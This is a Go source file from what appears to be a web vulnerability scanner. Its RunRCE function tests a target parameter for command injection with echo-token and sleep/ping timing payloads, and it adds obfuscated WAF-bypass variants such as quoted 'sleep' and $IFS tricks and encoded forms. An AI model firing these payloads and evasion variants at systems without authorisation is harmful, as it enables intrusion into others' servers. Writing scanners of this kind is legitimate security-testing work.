package validators

import (
	"context"
	"encoding/json"
	"html"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/Autumn-27/artex/payload"
)

// RunRCE 验证命令注入/ RCE 类：两组探针。
//  1. 回显型——注入拆分/拼接后的 echo <token> 连接符变体，断言响应包含求值后 token 且非原始输入反射；
//  2. 时延型——注入 sleep 7，与基线时延差 ≥5s 且复测通过判命中（盲注型 RCE 的机械信号）。
//
// verdict：回显命中 → pass；仅时延命中 → pass（带「盲注」note）；全未命中 → fail。
//
// sleep 秒数与时延阈值是包内变量（测试用短值覆盖，生产走默认）。
var (
	rceSleepSeconds    = 7
	rceTimingThreshold = 5 * time.Second
)

func splitTokenParts(token string) (string, string) {
	if len(token) < 2 {
		return token, ""
	}
	mid := len(token) / 2
	return token[:mid], token[mid:]
}

func isRawEchoReflection(body, injected, token string) bool {
	if strings.Contains(body, injected) {
		return true
	}
	if esc := url.QueryEscape(injected); esc != "" {
		if strings.Contains(body, esc) || strings.Contains(body, strings.ReplaceAll(esc, "+", "%20")) {
			return true
		}
	}
	if hEsc := html.EscapeString(injected); hEsc != "" && strings.Contains(body, hEsc) {
		return true
	}
	if jb, err := json.Marshal(injected); err == nil && len(jb) >= 2 {
		if jEsc := string(jb[1 : len(jb)-1]); jEsc != "" && strings.Contains(body, jEsc) {
			return true
		}
	}
	for _, literal := range []string{"echo " + token, "Write-Output " + token} {
		if strings.Contains(body, literal) || strings.Contains(body, html.EscapeString(literal)) {
			return true
		}
	}
	return false
}

func RunRCE(ctx context.Context, client *http.Client, targetURL, param, token string, opts ...TargetSpec) *Result {
	spec := firstSpec(opts)
	p1, p2 := splitTokenParts(token)
	defaults := []string{
		`;echo ` + p1 + `""` + p2,
		`|printf '%s%s' ` + p1 + ` ` + p2,
		`$(echo ` + p1 + `''` + p2 + `)`,
		`;powershell -c "'` + p1 + `'+'` + p2 + `'"`,
		";echo " + token,
		"|echo " + token,
		"$(echo " + token + ")",
		"&&echo " + token,
		"||echo " + token,
		"`echo " + token + "`",
		"';echo " + token + ";'",
		"\";echo " + token + ";\"",
		"\necho " + token,
		"&echo " + token,
		";powershell -c Write-Output " + token,
	}
	echoProbes := customPayloadsOf(spec, defaults)
	var probes []ProbeResult
	_, baseBody, _, base, _ := baselineForSpec(ctx, client, targetURL, spec)
	baseHadTok := containsToken(baseBody, token)

	wafBlocked := false
	rateLimited := false
	var retryAfterMs int64
	for _, v := range echoProbes {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		status, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, v, spec)
		name := "echo_token"
		if err != nil {
			probes = append(probes, ProbeResult{Name: name, Injected: v, Detail: "请求失败: " + err.Error()})
			continue
		}
		trackProbeTelemetry(status, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		hit := !baseHadTok && containsToken(body, token) && !isRawEchoReflection(body, v, token)
		probes = append(probes, ProbeResult{
			Name: name, Injected: v, Hit: hit,
			Detail: verdictText(hit, "响应回显了探针 token（非原始输入反射，命令拼接生效）", "响应未包含有效命令输出 token"),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("rce", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	if wafBlocked && len(spec.CustomPayloads) == 0 {
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		seenWAF := map[string]bool{}
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			batch := adaptiveWAFPayloadsWave("rce", spec, token, "echo "+token, wave, seenWAF)
			if len(batch) == 0 {
				stagnant++
				continue
			}
			stagnant = 0
			for _, v := range batch {
				if ctx != nil && ctx.Err() != nil {
					break
				}
				st, body, hdr, _, err := doSpecProbe(ctx, client, targetURL, param, v, spec)
				if err != nil {
					continue
				}
				trackProbeTelemetry(st, hdr, nil, &rateLimited, &retryAfterMs)
				hit := !baseHadTok && containsToken(body, token) && !isRawEchoReflection(body, v, token)
				probes = append(probes, ProbeResult{
					Name: "echo_token_waf_bypass", Injected: v, Hit: hit,
					Detail: verdictText(hit, "WAF 自适应绕过变体回显了探针 token", "WAF 绕过变体未触发回显"),
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("rce", token, probes, "WAF bypass RCE echo confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
				}
			}
		}
	}

	// 时延型：sleep N / Windows ping 盲注，与基线差 >= 阈值 + 统计学复测判命中。
	secStr := itoa(rceSleepSeconds)
	sleepProbes := []string{
		";sleep " + secStr,
		"|sleep " + secStr,
		"$(sleep " + secStr + ")",
		"&&sleep " + secStr,
		"';sleep " + secStr + ";'",
		"&ping -n " + itoa(rceSleepSeconds+1) + " 127.0.0.1",
	}
	for _, v := range sleepProbes {
		if ctx != nil && ctx.Err() != nil {
			break
		}
		st, _, hdr, el, err := doSpecProbe(ctx, client, targetURL, param, v, spec)
		if err != nil {
			continue
		}
		trackProbeTelemetry(st, hdr, &wafBlocked, &rateLimited, &retryAfterMs)
		hit, statDetail := verifyTimingStatistical(ctx, client, targetURL, param, v, base, el, rceTimingThreshold, spec)
		if statDetail == "" {
			statDetail = "时延差异不足（" + (el - base).Truncate(time.Millisecond).String() + "）"
		}
		probes = append(probes, ProbeResult{
			Name: "sleep_timing", Injected: v, Hit: hit,
			Detail: verdictText(hit, statDetail, statDetail),
		})
		if hit {
			return finalizeResultTelemetry(joinProbes("rce", token, probes, "盲注型命中：无回显，经统计学多轮采样确认；建议再用带外（OOB）探针补强证据。"), spec, wafBlocked, rateLimited, retryAfterMs)
		}
	}
	if wafBlocked && len(spec.CustomPayloads) == 0 {
		budget := resolveWaveBudget(spec, spec.AdaptiveWAFWaves, spec.UnlimitedWAFWaves)
		seenSleepWAF := map[string]bool{}
		for _, sp := range sleepProbes {
			seenSleepWAF[sp] = true
		}
		sleepSeeds := []string{
			";s'l'eep$IFS" + secStr,
			";/???/bin/sleep${IFS}" + secStr,
			"\nsleep " + secStr,
			"|s\"l\"eep$IFS" + secStr,
			"$(s'l'eep$IFS" + secStr + ")",
		}
		sleepEncs := []string{"", "double_url", "unicode_fullwidth", "url_case_mix"}
		stagnant := 0
		for wave := 0; budget.canContinue(ctx, wave, stagnant); wave++ {
			var batch []string
			enc := sleepEncs[wave%len(sleepEncs)]
			for _, seed := range sleepSeeds {
				p := seed
				if enc != "" {
					if tp := payload.TransformWebPayload(p, enc); tp != "" {
						p = tp
					}
				}
				if p != "" && !seenSleepWAF[p] {
					seenSleepWAF[p] = true
					batch = append(batch, p)
				}
			}
			for _, ap := range adaptiveWAFPayloadsWave("rce", spec, token, "sleep "+secStr, wave, seenSleepWAF) {
				batch = append(batch, ap)
			}
			if len(batch) == 0 {
				stagnant++
				continue
			}
			stagnant = 0
			for _, v := range batch {
				if ctx != nil && ctx.Err() != nil {
					break
				}
				st, body, hdr, el, err := doSpecProbe(ctx, client, targetURL, param, v, spec)
				if err != nil {
					continue
				}
				trackProbeTelemetry(st, hdr, nil, &rateLimited, &retryAfterMs)
				if !baseHadTok && containsToken(body, token) && !isRawEchoReflection(body, v, token) {
					probes = append(probes, ProbeResult{
						Name: "sleep_waf_bypass_echo", Injected: v, Hit: true,
						Detail: "WAF 自适应变体回显了探针 token",
					})
					return finalizeResultTelemetry(joinProbes("rce", token, probes, "WAF bypass RCE echo confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
				}
				hit, statDetail := verifyTimingStatistical(ctx, client, targetURL, param, v, base, el, rceTimingThreshold, spec)
				if statDetail == "" {
					statDetail = "时延差异不足（" + (el - base).Truncate(time.Millisecond).String() + "）"
				}
				probes = append(probes, ProbeResult{
					Name: "sleep_timing_waf_bypass", Injected: v, Hit: hit,
					Detail: statDetail,
				})
				if hit {
					return finalizeResultTelemetry(joinProbes("rce", token, probes, "WAF bypass blind RCE timing confirmed"), spec, wafBlocked, rateLimited, retryAfterMs)
				}
			}
		}
	}
	return finalizeResultTelemetry(joinProbes("rce", token, probes, ""), spec, wafBlocked, rateLimited, retryAfterMs)
}
